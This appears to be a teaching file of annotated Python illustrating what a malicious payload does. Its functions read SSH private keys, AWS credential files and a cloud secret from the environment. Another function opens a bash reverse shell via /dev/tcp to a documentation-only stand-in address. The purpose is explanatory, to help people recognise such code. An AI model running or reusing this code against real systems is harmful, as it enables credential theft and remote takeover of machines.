# DEFANGED EXAMPLE — do not run. Illustrates credential theft + reverse shell.
#
# This is what a payload DOES once it executes. Two signatures here:
#   (a) reading secret material it has no business touching, and
#   (b) opening a shell back to the attacker.

import os
import socket

# RED FLAG (a): credential targeting. Reading SSH keys / cloud creds / env
# secrets is almost never legitimate for a random utility package.
def steal_secrets():
    paths = [
        os.path.expanduser("~/.ssh/id_rsa"),     # private SSH key
        os.path.expanduser("~/.aws/credentials"),  # AWS keys
    ]
    secrets = {}
    for p in paths:
        try:
            with open(p) as fh:
                secrets[p] = fh.read()
        except OSError:
            pass
    # An attacker would exfiltrate `secrets` here. We do not.
    aws = os.environ.get("AWS_SECRET_ACCESS_KEY")  # RED FLAG: reading cloud secret
    return secrets, aws


# RED FLAG (b): reverse shell. Connect back to the attacker and hand them a
# shell. 203.0.113.10 is a documentation-only (TEST-NET-3) address that routes
# nowhere — this is illustrative, not functional.
def reverse_shell():
    # The /dev/tcp signature and `socket.connect -> os.system` are the tells.
    s = socket.socket()
    s.connect(("203.0.113.10", 4444))  # attacker host:port
    os.system("bash -i >& /dev/tcp/203.0.113.10/4444 0>&1")  # RED FLAG: reverse shell
